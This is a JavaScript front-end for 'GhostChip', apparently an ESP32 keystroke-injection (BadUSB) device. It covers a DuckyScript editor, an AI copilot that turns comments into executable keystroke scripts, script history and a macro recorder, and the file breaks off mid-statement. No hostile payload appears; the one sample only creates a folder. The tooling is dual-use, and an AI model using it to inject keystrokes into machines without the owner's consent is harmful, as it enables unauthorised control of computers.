// ═══════════════════════════════════════════════════
//  GhostChip — App Logic
// ═══════════════════════════════════════════════════

const $ = id => document.getElementById(id);
let GROQ_KEY = localStorage.getItem('gc_groq_key') || '';
const GROQ_MODEL = 'qwen/qwen3.8-27b';
const WARN_KEY = 'gc_legal_v2';

// ═══════════════════════════════════════════════════
//  Global Application State
// ═══════════════════════════════════════════════════
var kbActiveMods = { shift: false, ctrl: false, alt: false, gui: false };
var simRunning = false, simAbort = false;
var targetOS = 'windows';
var scOS = 'windows';
var scCmdType = 'run';
var neo = { on: false, bright: 80, r: 0, g: 255, b: 65 };
var isRunning = false, execPoll = null, lastLogLen = 0;
var selectedSsid = null;
var ddPoll = null, ddSeen = 0;
var voiceRecog = null, isListening = false;


// ─── Smart Base URL ───
// When served from the ESP32 (same origin) → use relative URLs (no CORS)
// When opened as file:// or from another host → use absolute URL
function BASE() {
  const h = location.hostname;
  // Same origin: relative path, no CORS needed
  if (h === 'ghostchip.local' || h.startsWith('192.168.') || h === '4.1') return '';
  // External: use configured host
  return 'http://' + ($('ipInput')?.value?.trim() || 'ghostchip.local');
}
function isRemote() { return BASE() !== ''; }

var useProxy = false;
async function checkProxy() {
  if (location.hostname === 'localhost' || location.hostname === '127.0.0.1') {
    try {
      const r = await fetch('/proxy?url=' + encodeURIComponent('http://ghostchip.local/')).catch(() => null);
      if (r && r.status !== 404) {
        useProxy = true;
        console.log('[GhostChip] CORS Proxy detected and enabled.');
      } else {
        console.log('[GhostChip] CORS Proxy not running. Falling back to direct requests.');
      }
    } catch (e) {
      useProxy = false;
      console.log('[GhostChip] CORS Proxy check failed. Falling back to direct requests.', e);
    }
  }
}
checkProxy();

function getProxyUrl(url) {
  if (useProxy) {
    return '/proxy?url=' + encodeURIComponent(url);
  }
  return url;
}





// ─── Device Fetch Helper ───
// Handles CORS transparently: same-origin uses normal fetch, cross-origin uses no-cors
async function deviceFetch(path, opts = {}) {
  const url = BASE() + path;
  if (isRemote()) {
    // Cross-origin: must use no-cors for POST, means opaque response
    opts.mode = 'no-cors';
  }
  return fetch(url, opts);
}

// Same as deviceFetch but for GET requests that need JSON response
// Falls back to XMLHttpRequest which works on some ESP32 setups with CORS headers
async function deviceGet(path) {
  const url = getProxyUrl(BASE() + path);
  try {
    const r = await fetch(url, { cache: 'no-store' });
    return await r.json();
  } catch (e) {
    // If CORS blocks fetch, try XHR as fallback
    return new Promise((resolve, reject) => {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', url, true);
      xhr.setRequestHeader('Accept', '*/*');
      xhr.onload = () => {
        try { resolve(JSON.parse(xhr.responseText)); }
        catch { reject(new Error('Invalid JSON')); }
      };
      xhr.onerror = () => reject(new Error('Network error'));
      xhr.timeout = 8000;
      xhr.ontimeout = () => reject(new Error('Timeout'));
      xhr.send();
    });
  }
}

// ─── Toast ───
function toast(msg, type = 'ok', dur = 3500) {
  const el = document.createElement('div');
  el.className = 'toast-item ' + type;
  const icons = { ok: '✓', err: '✗', warn: '⚠' };
  el.innerHTML = `<span>${icons[type] || '✓'}</span><span style="flex:1">${msg}</span>`;
  $('toasts').appendChild(el);
  setTimeout(() => { el.style.opacity = '0'; el.style.transition = 'opacity .3s'; setTimeout(() => el.remove(), 300); }, dur);
}

// ─── Boot Sequence ───
const BOOT_LINES = [
  '> init esp32-s3 core...',
  '> loading drivers...',
  '> mounting spiffs...',
  '> starting wifi ap...',
  '> loading eeprom...',
  '> hid keyboard ready...',
  '> neopixel init...',
  '> web server online...',
  '> ghost chip ready ✓',
];
(function boot() {
  let i = 0;
  const log = $('bootLog'), bar = $('bootBar'), overlay = $('boot');
  let bootFinished = false;
  function finishBoot() {
    if (bootFinished) return;
    bootFinished = true;
    overlay.classList.add('done');
    setTimeout(() => {
      overlay.style.display = 'none';
      $('app').style.display = 'flex';
      if (!sessionStorage.getItem(WARN_KEY)) $('legalModal').style.display = 'flex';
      try { initApp(); }
      catch (e) {
        console.error('[GhostChip] init failed:', e);
        toast('Startup recovered. Check settings if a feature is offline.', 'warn', 4500);
      }
    }, 700);
  }
  function next() {
    if (i >= BOOT_LINES.length) {
      setTimeout(finishBoot, 400);
      return;
    }
    log.innerHTML += BOOT_LINES[i] + '<br>';
    log.scrollTop = log.scrollHeight;
    bar.style.width = Math.round(((i + 1) / BOOT_LINES.length) * 100) + '%';
    i++;
    setTimeout(next, 180 + Math.random() * 120);
  }
  next();
  setTimeout(finishBoot, 5000);
})();

$('acceptBtn').addEventListener('click', () => {
  sessionStorage.setItem(WARN_KEY, '1');
  $('legalModal').style.display = 'none';
});

// ─── Init ───
function initApp() {
  // Restore IP
  const savedIp = localStorage.getItem('gc_ip');
  if (savedIp && $('ipInput')) $('ipInput').value = savedIp;
  // Restore script
  const savedScript = localStorage.getItem('gc_script');
  if (savedScript) { $('editor').value = savedScript; updateLines(); }
  // Auto-save
  $('editor').addEventListener('input', () => {
    updateLines();
    localStorage.setItem('gc_script', $('editor').value);
  });
  if ($('ipInput')) $('ipInput').addEventListener('change', () => localStorage.setItem('gc_ip', $('ipInput').value.trim()));
  // Try loading API key from device EEPROM if we don't have one locally
  loadApiKeyFromDevice();
  // Check SD presence (retry while the device finishes booting)
  checkSdStatus();
  setTimeout(checkSdStatus, 2500);
  setTimeout(checkSdStatus, 7000);
}

// Show/hide the "no SD card" banner based on /info.sdCard
async function checkSdStatus() {
  const b = $('sdBanner');
  if (!b) return;
  try {
    const d = await deviceGet('/info');
    if (d && typeof d.sdCard !== 'undefined') b.hidden = (d.sdCard !== false) ? true : false;
  } catch (e) { /* device unreachable yet — leave banner as-is, retry later */ }
}

// ─── Navigation ───
function goPage(name, btn) {
  document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.querySelectorAll('.tool-panel').forEach(p => p.classList.remove('open'));
  document.body.classList.remove('tool-drawer-open');
  $('page-' + name).classList.add('active');
  btn.classList.add('active');
  // Scroll to top
  document.querySelector('.pages').scrollTop = 0;
  if (name === 'settings') loadTelegramStatus();
}
async function showSettings() {
  document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.querySelectorAll('.tool-panel').forEach(p => p.classList.remove('open'));
  document.body.classList.remove('tool-drawer-open');
  $('page-settings').classList.add('active');
  document.querySelectorAll('.nav-item')[4].classList.add('active');
  
  try {
    const data = await deviceGet('/info');
    if (data.typingDelay !== undefined && $('typingDelayInput')) {
      $('typingDelayInput').value = data.typingDelay;
    }
  } catch (e) {
    console.warn("Could not fetch info for settings", e);
  }
  loadTelegramStatus();
  loadButtonScripts();
  renderThemeGrid();
  loadApConfig();
  if (typeof cdcLoadStatus === 'function') cdcLoadStatus();
}

// ─── Line Numbers + Syntax Highlighting ───
const DUCKY_CMDS = /^(DELAY|STRING|ENTER|GUI|ALT|CTRL|SHIFT|TAB|SPACE|REPEAT|DEFAULTDELAY|DEFAULT_DELAY|PRINT|PRINTLN|WINDOWS|COMMAND|MENU|APP|DELETE|HOME|END|INSERT|PAGEUP|PAGEDOWN|UPARROW|DOWNARROW|LEFTARROW|RIGHTARROW|SCROLLLOCK|NUMLOCK|BREAK|PAUSE|ESC|ESCAPE)(?=\s|$)/;
const DUCKY_KEYS = /\b(F[1-9]|F1[0-2]|UP|DOWN|LEFT|RIGHT|CAPSLOCK|BACKSPACE|PRINTSCREEN)\b/g;
const DUCKY_MODS = /\b(CTRL|SHIFT|ALT|GUI|COMMAND|WINDOWS)\b/g;

function highlightDucky(code) {
  return code.split('\n').map(line => {
    const trimmed = line.trimStart();
    // Comments
    if (trimmed.startsWith('REM')) return `<span class="hl-rem">${escHtml(line)}</span>`;
    // STRING lines
    if (trimmed.startsWith('STRING ') || trimmed.startsWith('PRINTLN ') || trimmed.startsWith('PRINT ')) {
      const sp = line.indexOf(' ');
      return `<span class="hl-cmd">${escHtml(line.slice(0, sp))}</span> <span class="hl-str">${escHtml(line.slice(sp + 1))}</span>`;
    }
    // DELAY with numbers
    if (trimmed.startsWith('DELAY ') || trimmed.startsWith('DEFAULTDELAY ') || trimmed.startsWith('DEFAULT_DELAY ')) {
      const sp = line.indexOf(' ');
      return `<span class="hl-cmd">${escHtml(line.slice(0, sp))}</span> <span class="hl-num">${escHtml(line.slice(sp + 1))}</span>`;
    }
    // REPEAT
    if (trimmed.startsWith('REPEAT ')) {
      const sp = line.indexOf(' ');
      return `<span class="hl-cmd">${escHtml(line.slice(0, sp))}</span> <span class="hl-num">${escHtml(line.slice(sp + 1))}</span>`;
    }
    // Commands with modifiers/keys
    let hl = escHtml(line);
    hl = hl.replace(/^(\s*)(CTRL|SHIFT|ALT|GUI|COMMAND|WINDOWS)\b/g, '$1<span class="hl-mod">$2</span>');
    hl = hl.replace(DUCKY_CMDS, '<span class="hl-cmd">$1</span>');
    hl = hl.replace(DUCKY_KEYS, '<span class="hl-key">$1</span>');
    hl = hl.replace(/\b(CTRL|SHIFT|ALT|GUI|COMMAND|WINDOWS)\b/g, '<span class="hl-mod">$1</span>');
    return hl;
  }).join('\n');
}
function escHtml(s) { return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); }

function updateLines() {
  const ed = $('editor');
  const code = ed ? ed.value : '';
  const lines = code.split('\n').length;
  $('lineNums').innerHTML = Array.from({ length: lines }, (_, i) => `<span>${i + 1}</span>`).join('');
  $('lineCount').textContent = lines + ' line' + (lines !== 1 ? 's' : '');
  // Syntax highlight overlay
  const hl = $('editorHighlight');
  if (hl) hl.querySelector('code').innerHTML = highlightDucky(code) + '\n';
  // Re-sync scroll position after content update
  if (ed) {
    const st = ed.scrollTop;
    $('lineNums').scrollTop = st;
    if (hl) {
      const code = hl.querySelector('code');
      if (code) code.style.transform = `translateY(-${st}px)`;
    }
  }
}
updateLines();
// Sync scroll between editor, line-numbers, and highlight overlay
const edEl = $('editor');
if (edEl) {
  edEl.addEventListener('scroll', () => {
    const hl = $('editorHighlight');
    const ln = $('lineNums');
    const st = edEl.scrollTop;
    const sl = edEl.scrollLeft;
    // Sync line numbers
    if (ln) ln.scrollTop = st;
    // Sync highlight: translate the inner code element to match scroll
    if (hl) {
      const code = hl.querySelector('code');
      if (code) code.style.transform = `translateY(-${st}px) translateX(-${sl}px)`;
    }
  });
}

// ═══════════════════════════════════════════════════
//  ⚡ AUTOCOMPLETE & AI COPILOT SUGGESTIONS
// ═══════════════════════════════════════════════════
const DUCKY_AUTOCOMPLETE_ITEMS = [
  { cmd: 'DELAY', desc: 'Delay in ms', sample: 'DELAY 500' },
  { cmd: 'STRING', desc: 'Type string', sample: 'STRING hello' },
  { cmd: 'ENTER', desc: 'Press Enter key', sample: 'ENTER' },
  { cmd: 'GUI', desc: 'GUI / Super key', sample: 'GUI r' },
  { cmd: 'ALT', desc: 'Alt key modifier', sample: 'ALT F4' },
  { cmd: 'CTRL', desc: 'Control modifier', sample: 'CTRL c' },
  { cmd: 'SHIFT', desc: 'Shift modifier', sample: 'SHIFT ENTER' },
  { cmd: 'TAB', desc: 'Tab key', sample: 'TAB' },
  { cmd: 'SPACE', desc: 'Space key', sample: 'SPACE' },
  { cmd: 'REM', desc: 'Comment (Triggers AI Copilot)', sample: 'REM Open terminal' },
  { cmd: 'REPEAT', desc: 'Repeat last command', sample: 'REPEAT 3' },
  { cmd: 'DEFAULTDELAY', desc: 'Set default delay', sample: 'DEFAULTDELAY 100' },
  { cmd: 'ESCAPE', desc: 'Escape key', sample: 'ESCAPE' },
  { cmd: 'BACKSPACE', desc: 'Backspace key', sample: 'BACKSPACE' },
  { cmd: 'CAPSLOCK', desc: 'Caps lock key', sample: 'CAPSLOCK' },
  { cmd: 'UP', desc: 'Up arrow key', sample: 'UP' },
  { cmd: 'DOWN', desc: 'Down arrow key', sample: 'DOWN' },
  { cmd: 'LEFT', desc: 'Left arrow key', sample: 'LEFT' },
  { cmd: 'RIGHT', desc: 'Right arrow key', sample: 'RIGHT' }
];

var acActiveIdx = 0;
var acFiltered = [];
var aiSuggestTimer = null;
var currentAiSuggestion = '';
var aiSuggestLineIndex = -1;

function getCursorLineInfo() {
  const ed = $('editor');
  if (!ed) return null;
  const val = ed.value;
  const pos = ed.selectionStart;
  const lineStart = val.lastIndexOf('\n', pos - 1) + 1;
  let lineEnd = val.indexOf('\n', pos);
  if (lineEnd === -1) lineEnd = val.length;
  const currentLine = val.slice(lineStart, lineEnd);
  const textBeforeCursor = val.slice(lineStart, pos);
  return { val, pos, lineStart, lineEnd, currentLine, textBeforeCursor };
}

function handleEditorInput() {
  updateLines();
  const info = getCursorLineInfo();
  if (!info) return;

  // Keyword Autocomplete check
  const wordMatch = info.textBeforeCursor.match(/([a-zA-Z]{1,15})$/);
  if (wordMatch && !info.textBeforeCursor.trimStart().startsWith('REM')) {
    const query = wordMatch[1].toUpperCase();
    acFiltered = DUCKY_AUTOCOMPLETE_ITEMS.filter(item => item.cmd.startsWith(query) && item.cmd !== query);
    if (acFiltered.length > 0) {
      showAcDropdown(acFiltered);
    } else {
      hideAcDropdown();
    }
  } else {
    hideAcDropdown();
  }
}

function showAcDropdown(items) {
  const dd = $('acDropdown');
  if (!dd) return;
  acActiveIdx = 0;
  dd.innerHTML = items.map((item, i) => `
    <div class="ac-item ${i === 0 ? 'active' : ''}" onclick="acSelectIndex(${i})">
      <span class="ac-item-cmd">${item.cmd}</span>
      <span class="ac-item-desc">${item.desc}</span>
      <span class="ac-item-hint">↵ Tab</span>
    </div>
  `).join('');
  dd.style.display = 'block';
  dd.style.bottom = '10px';
  dd.style.left = '45px';
}

function hideAcDropdown() {
  const dd = $('acDropdown');
  if (dd) dd.style.display = 'none';
  acFiltered = [];
}

function acSelectIndex(idx) {
  if (idx < 0 || idx >= acFiltered.length) return;
  const item = acFiltered[idx];
  const info = getCursorLineInfo();
  if (!info) return;
  const ed = $('editor');
  const wordMatch = info.textBeforeCursor.match(/([a-zA-Z]{1,15})$/);
  if (!wordMatch) return;

  const replaceLen = wordMatch[1].length;
  const start = info.pos - replaceLen;
  ed.value = ed.value.slice(0, start) + item.cmd + ' ' + ed.value.slice(info.pos);
  ed.selectionStart = ed.selectionEnd = start + item.cmd.length + 1;
  hideAcDropdown();
  updateLines();
  ed.focus();
}

// Key listener for Tab / Arrow / Enter keys in editor
function handleEditorKeyDown(e) {
  const dd = $('acDropdown');
  const acOpen = dd && dd.style.display === 'block';

  if (acOpen) {
    if (e.key === 'ArrowDown') {
      e.preventDefault();
      acActiveIdx = (acActiveIdx + 1) % acFiltered.length;
      updateAcActiveItem();
      return;
    }
    if (e.key === 'ArrowUp') {
      e.preventDefault();
      acActiveIdx = (acActiveIdx - 1 + acFiltered.length) % acFiltered.length;
      updateAcActiveItem();
      return;
    }
    if (e.key === 'Tab' || e.key === 'Enter') {
      e.preventDefault();
      acSelectIndex(acActiveIdx);
      return;
    }
    if (e.key === 'Escape') {
      hideAcDropdown();
      return;
    }
  }

  // Trigger AI Copilot ONLY when Enter key is pressed on a complete REM line
  if (e.key === 'Enter') {
    const info = getCursorLineInfo();
    if (info) {
      const trimmed = info.currentLine.trim();
      if (trimmed.startsWith('REM ') && trimmed.length > 5) {
        // Trigger AI Copilot generation after line commit
        setTimeout(() => triggerAiCopilot(trimmed), 100);
      }
    }
  }

  // AI Copilot acceptance with Tab key
  const bar = $('aiSuggestBar');
  if (bar && bar.style.display !== 'none' && currentAiSuggestion && e.key === 'Tab') {
    e.preventDefault();
    acAcceptAiSuggestion();
    return;
  }
}

function updateAcActiveItem() {
  const items = document.querySelectorAll('.ac-item');
  items.forEach((it, i) => {
    if (i === acActiveIdx) it.classList.add('active');
    else it.classList.remove('active');
  });
}

// ─── AI DuckyScript Cleaner & Output Hardener ───
function cleanDuckyScriptOutput(rawText) {
  if (!rawText) return '';
  let text = String(rawText).trim();

  // 1. Strip <think>...</think> tags (reasoning models)
  text = text.replace(/<think>[\s\S]*?<\/think>/gi, '').trim();

  // 2. Strip markdown code blocks
  const codeMatch = text.match(/```(?:duckyscript|bash|sh|text|plaintext)?\n([\s\S]*?)```/i);
  if (codeMatch && codeMatch[1].trim()) {
    text = codeMatch[1].trim();
  } else {
    text = text.replace(/```[\w]*\n?/g, '').trim();
  }

  // 3. Fix key syntax errors
  text = text.replace(/^GUI\s+space\b/gim, 'GUI SPACE');
  text = text.replace(/^gui\s+space\b/gim, 'GUI SPACE');
  text = text.replace(/^gui\s+/gim, 'GUI ');
  // GUI + single uppercase letter must be lowercase (e.g. GUI R → GUI r, GUI X → GUI x)
  // DuckyScript requires: GUI r (Run), GUI x (Win+X), GUI d (Desktop), etc.
  // Only match a single letter followed by end-of-line or whitespace (not part of a longer word like SPACE)
  text = text.replace(/^(GUI )([A-Z])(?=[^A-Z]|$)/gm, (_, prefix, letter) => prefix + letter.toLowerCase());
  text = text.replace(/^string\s+/gim, 'STRING ');
  text = text.replace(/^delay\s+/gim, 'DELAY ');
  text = text.replace(/^enter\b/gim, 'ENTER');
  text = text.replace(/^tab\b/gim, 'TAB');
  text = text.replace(/^escape\b/gim, 'ESCAPE');
  text = text.replace(/^backspace\b/gim, 'BACKSPACE');

  // 4. Strict Line-by-Line Filtering: Discard any English self-talk/prose lines!
  const lines = text.split('\n');
  const validLines = [];
  const cmdRegex = /^(?:GUI|STRING|DELAY|ENTER|TAB|SPACE|CTRL|ALT|SHIFT|F\d{1,2}|UPARROW|DOWNARROW|LEFTARROW|RIGHTARROW|REPEAT|DEFAULTDELAY|DEFAULT_DELAY|ESCAPE|BACKSPACE|DELETE|CAPSLOCK|UP|DOWN|LEFT|RIGHT)\b/i;

  for (let l of lines) {
    const trimmed = l.trim();
    if (!trimmed) continue;

    if (cmdRegex.test(trimmed)) {
      validLines.push(trimmed);
    } else if (/^REM\b/i.test(trimmed)) {
      const remText = trimmed.substring(3).trim();
      // Discard REM lines if they are AI self-talk or paragraphs (>80 chars or contains AI prose words)
      if (remText.length <= 80 && !/(?:actually|the user|wants me|I need to|we need|let's|here is|thinking|reasoning|should be|step \d|analyze|determine)/i.test(remText)) {
        validLines.push(trimmed);
      }
    }
  }

  // 5. Auto-insert ENTER after terminal STRING commands & DELAY 2000 after action lines
  const outputLines = [];
  const actionRegex = /^(?:GUI|STRING|ENTER|TAB|SPACE|CTRL|ALT|SHIFT|F\d{1,2}|UPARROW|DOWNARROW|LEFTARROW|RIGHTARROW)\b/i;

  for (let i = 0; i < validLines.length; i++) {
    const current = validLines[i].trim();
    if (!current) continue;
    outputLines.push(current);

    // If current line is a terminal command typed via STRING (e.g. STRING terminal, STRING mkdir ducky)
    // ensure an ENTER keypress follows so the command actually executes!
    if (/^STRING\b/i.test(current)) {
      let nextNonEmpty = '';
      for (let j = i + 1; j < validLines.length; j++) {
        if (validLines[j].trim()) {
          nextNonEmpty = validLines[j].trim();
          break;
        }
      }
      if (!/^ENTER\b/i.test(nextNonEmpty) && !/^DELAY\b/i.test(nextNonEmpty)) {
        outputLines.push('DELAY 2000');
        outputLines.push('ENTER');
        outputLines.push('DELAY 2000');
      }
    } else if (actionRegex.test(current) && !/^ENTER\b/i.test(current)) {
      let nextLine = '';
      for (let j = i + 1; j < validLines.length; j++) {
        if (validLines[j].trim()) {
          nextLine = validLines[j].trim();
          break;
        }
      }
      if (!/^DELAY\b/i.test(nextLine)) {
        outputLines.push('DELAY 2000');
      }
    }
  }

  return outputLines.join('\n').trim();
}

// ─── AI Copilot Inline Engine ───
async function triggerAiCopilot(remComment) {
  const keyToUse = GROQ_KEY || localStorage.getItem('gc_groq_key') || '';
  if (!keyToUse || keyToUse.length < 5) return;

  const endpoint = 'https://api.groq.com/openai/v1/chat/completions';
  const modelToUse = GROQ_MODEL;

  const bar = $('aiSuggestBar');
  const loading = $('aiSuggestLoading');
  const inner = $('aiSuggestInner');
  const textEl = $('aiSuggestText');
  if (!bar) return;

  bar.style.display = 'block';
  if (loading) loading.style.display = 'flex';
  if (inner) inner.style.display = 'none';

  const headers = { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + keyToUse };

  try {
    const res = await fetch(endpoint, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        model: modelToUse,
        messages: [
          {
            role: 'system',
            content: `STRICT DUCKYSCRIPT SYNTAX RULES:
1. ALL DuckyScript keywords and key names MUST be UPPERCASE (e.g. GUI SPACE, ENTER, STRING, DELAY 2000). NEVER write "GUI space".
2. EXECUTING TERMINAL COMMANDS: Every shell command typed with "STRING <cmd>" MUST be followed by "ENTER" to execute it!
   Example:
   GUI SPACE
   DELAY 2000
   STRING terminal
   DELAY 2000
   ENTER
   DELAY 2000
   STRING mkdir ducky
   DELAY 2000
   ENTER
   DELAY 2000
   STRING cd ducky
   DELAY 2000
   ENTER
   DELAY 2000
   STRING echo "What is a HID attack?" > ducky.txt
   DELAY 2000
   ENTER
3. Always insert DELAY 2000 after each action line.
4. Output ONLY raw executable DuckyScript code lines. DO NOT output reasoning, thinking process, preamble, or markdown. User comment: "${remComment}".`
          },
          { role: 'user', content: remComment }
        ],
        temperature: 0.6,
        top_p: 0.95,
        max_tokens: 2048,
        max_completion_tokens: 2048,
        stop: null
      })
    });
    if (!res.ok) throw new Error('AI Copilot request failed');
    const data = await res.json();
    let raw = data.choices?.[0]?.message?.content?.trim() || '';
    let script = cleanDuckyScriptOutput(raw);

    if (script) {
      currentAiSuggestion = script;
      if (textEl) textEl.textContent = script.split('\n').join(' ↵ ');
      if (loading) loading.style.display = 'none';
      if (inner) inner.style.display = 'flex';
    } else {
      acDismissAiSuggestion();
    }
  } catch (e) {
    acDismissAiSuggestion();
  }
}

function acAcceptAiSuggestion() {
  if (!currentAiSuggestion) return;
  const ed = $('editor');
  if (!ed) return;

  const info = getCursorLineInfo();
  if (info) {
    const insertPos = info.lineEnd;
    const prefix = ed.value.slice(0, insertPos);
    const suffix = ed.value.slice(insertPos);
    const addition = '\n' + currentAiSuggestion;
    ed.value = prefix + addition + suffix;
    ed.selectionStart = ed.selectionEnd = insertPos + addition.length;
  } else {
    ed.value += '\n' + currentAiSuggestion;
  }

  acDismissAiSuggestion();
  updateLines();
  saveScriptVersion('AI Copilot generated');
  localStorage.setItem('gc_script', ed.value);
  toast('AI Copilot applied ✓', 'ok', 1500);
}

function acDismissAiSuggestion() {
  currentAiSuggestion = '';
  const bar = $('aiSuggestBar');
  if (bar) bar.style.display = 'none';
}

// ═══════════════════════════════════════════════════
//  🕒 SCRIPT VERSIONING / AUTO-SAVE HISTORY
// ═══════════════════════════════════════════════════
function getScriptHistory() {
  try {
    return JSON.parse(localStorage.getItem('gc_script_history') || '[]');
  } catch (e) {
    return [];
  }
}

var logsFolderCreated = false;

async function saveVersionToDeviceLogs(script, timestampId, label) {
  try {
    // 1. First time: create /logs directory on memory card / SD card if not already created
    if (!logsFolderCreated) {
      try {
        await fmFetchPost('/fm/mkdir?path=%2Flogs');
        logsFolderCreated = true;
      } catch (e) {
        logsFolderCreated = true;
      }
    }

    // 2. Generate new filename every time using timestamp (e.g. log_20260819_211230.txt)
    const now = new Date();
    const pad = n => String(n).padStart(2, '0');
    const filename = `log_${now.getFullYear()}${pad(now.getMonth() + 1)}${pad(now.getDate())}_${pad(now.getHours())}${pad(now.getMinutes())}${pad(now.getSeconds())}.txt`;

    const uploadUrl = fmBase() + '/fm/upload?path=%2Flogs';
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([`REM --- GhostChip Log Snapshot --- \nREM Label: ${label}\nREM Created: ${now.toLocaleString()}\n\n${script}`], { type: 'text/plain' });
    const file = new File([blob], filename, { type: 'text/plain' });
    const fd = new FormData();
    fd.append('file', file, filename);

    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };

    await fetch(uploadUrl, opts);
  } catch (e) {
    console.log('[GhostChip] Memory card log write skipped:', e);
  }
}

function saveScriptVersion(label = 'Auto snapshot') {
  const script = $('editor')?.value || '';
  if (!script.trim()) return;

  const history = getScriptHistory();
  // Don't duplicate exact same top script
  if (history.length > 0 && history[0].script === script) return;

  const now = new Date();
  const timestampId = Date.now();
  const timeStr = now.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' }) + ' (' + (now.getMonth() + 1) + '/' + now.getDate() + ')';

  history.unshift({
    id: timestampId,
    timestamp: timeStr,
    script: script,
    label: label
  });

  // Limit to 30 snapshots in local memory
  if (history.length > 30) history.pop();
  localStorage.setItem('gc_script_history', JSON.stringify(history));

  // Store new log file on memory card in /logs folder
  saveVersionToDeviceLogs(script, timestampId, label);
}

function showHistoryModal() {
  const modal = $('historyModal');
  const list = $('historyList');
  if (!modal || !list) return;

  const history = getScriptHistory();
  if (history.length === 0) {
    list.innerHTML = '<div class="empty-state">No saved versions yet</div>';
  } else {
    list.innerHTML = history.map((item, index) => `
      <div class="fav-item" style="padding:8px 10px;margin-bottom:6px;border:1px solid var(--b1);border-radius:6px;background:var(--s2);display:flex;align-items:center;justify-content:space-between;gap:8px" onclick="restoreVersion(${index})">
        <div style="min-width:0;flex:1">
          <div style="font-size:0.75rem;font-weight:700;color:var(--white);white-space:nowrap;overflow:hidden;text-overflow:ellipsis">${escHtml(item.label)}</div>
          <div style="font-size:0.62rem;color:var(--dim2);font-family:var(--mono)">${escHtml(item.timestamp)} • ${item.script.split('\n').length} lines</div>
        </div>
        <button class="btn btn-ghost sm" style="padding:2px 8px;font-size:0.65rem">Restore ↵</button>
      </div>
    `).join('');
  }

  modal.style.display = 'flex';
}

function hideHistoryModal() {
  const modal = $('historyModal');
  if (modal) modal.style.display = 'none';
}

function restoreVersion(index) {
  const history = getScriptHistory();
  if (index < 0 || index >= history.length) return;
  const item = history[index];
  $('editor').value = item.script;
  updateLines();
  localStorage.setItem('gc_script', item.script);
  hideHistoryModal();
  toast('Restored version: ' + item.label + ' ✓', 'ok', 2000);
}

function clearHistoryVersions() {
  if (!confirm('Clear all version history?')) return;
  localStorage.removeItem('gc_script_history');
  showHistoryModal();
  toast('History cleared', 'ok');
}

// ═══════════════════════════════════════════════════
//  🔴 ACTION / MACRO RECORDER
// ═══════════════════════════════════════════════════
var isRecordingMacro = false;
var macroEvents = [];
var macroLastTime = 0;

function initMacroRecorder() {
  renderMacroStream();
}

var recActiveMods = { shift: false, ctrl: false, alt: false, gui: false };
var recCapsState = 0; // 0 = lowercase, 1 = single shift, 2 = caps lock ON
var lastRecCapsTapTime = 0;

function recToggleCaps() {
  const now = Date.now();
  if (now - lastRecCapsTapTime < 350) {
    // Instant double tap -> Caps Lock Locked ON
    recCapsState = 2;
  } else {
    // Single tap -> toggle between Shift (1) and Off (0)
    recCapsState = (recCapsState === 0) ? 1 : 0;
  }
  lastRecCapsTapTime = now;
  updateRecKeyCasing();
}

function updateRecKeyCasing() {
  const isCapsOn = recCapsState > 0;
  const capsEl = $('recCaps');
  const shiftEl = $('recShift');

  if (capsEl) {
    capsEl.classList.toggle('active', recCapsState === 2);
    capsEl.textContent = recCapsState === 2 ? 'CAPS 🔒' : 'CAPS';
  }
  if (shiftEl) {
    shiftEl.classList.toggle('active', recCapsState === 1);
  }

  // Update visual key labels on Action Recorder letter buttons
  document.querySelectorAll('.rec-letter').forEach(btn => {
    const origKey = btn.getAttribute('data-key') || btn.textContent.toLowerCase();
    btn.textContent = isCapsOn ? origKey.toUpperCase() : origKey.toLowerCase();
  });
}

function sendHidAction(action) {
  if (!action) return;
  let command = action;
  if (action.length === 1 && !/\s/.test(action)) {
    command = 'STRING ' + action;
  }
  deviceFetch('/', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'duckyscript=' + encodeURIComponent(command)
  }).catch(() => { });
}

const SHIFT_SYMBOL_MAP = {
  '`': '~', '1': '!', '2': '@', '3': '#', '4': '$', '5': '%', '6': '^', '7': '&', '8': '*', '9': '(', '0': ')',
  '-': '_', '=': '+', '[': '{', ']': '}', '\\': '|', ';': ':', "'": '"', ',': '<', '.': '>', '/': '?'
};

function recordVirtualKey(keyStr) {
  if (!isRecordingMacro) {
    return;
  }

  const modKey = keyStr.toLowerCase();
  // Check if keyStr is a modifier key (GUI, CTRL, ALT, SHIFT)
  if (['gui', 'ctrl', 'alt', 'shift'].includes(modKey)) {
    recActiveMods[modKey] = !recActiveMods[modKey];
    if (modKey === 'shift') {
      recCapsState = recActiveMods.shift ? 1 : 0;
      updateRecKeyCasing();
    }
    updateRecModVisuals();
    return;
  }

  const now = Date.now();
  const delay = Math.min(Math.max(now - macroLastTime, 50), 4000);
  macroLastTime = now;

  const isShiftActive = (recCapsState > 0 || recActiveMods.shift);

  let processedKey = keyStr;
  if (isShiftActive && SHIFT_SYMBOL_MAP[keyStr]) {
    processedKey = SHIFT_SYMBOL_MAP[keyStr];
  } else if (keyStr.length === 1 && /[a-zA-Z]/.test(keyStr)) {
    processedKey = (recCapsState > 0 || recActiveMods.shift) ? keyStr.toUpperCase() : keyStr.toLowerCase();
  }

  let mods = [];
  if (recActiveMods.ctrl) mods.push('CTRL');
  if (recActiveMods.alt) mods.push('ALT');
  if (recActiveMods.gui) mods.push('GUI');

  let finalAction = '';
  if (mods.length > 0) {
    const mainKey = (processedKey.length === 1 ? processedKey : processedKey.toUpperCase());
    finalAction = mods.join(' ') + ' ' + mainKey;
    // Reset modifiers after combo emission
    recActiveMods = { shift: false, ctrl: false, alt: false, gui: false };
    updateRecModVisuals();
  } else {
    finalAction = processedKey;
  }

  // Single character shift auto-reverts to lowercase
  if (recCapsState === 1 && keyStr.length === 1) {
    recCapsState = 0;
    recActiveMods.shift = false;
    updateRecKeyCasing();
    updateRecModVisuals();
  }

  macroEvents.push({
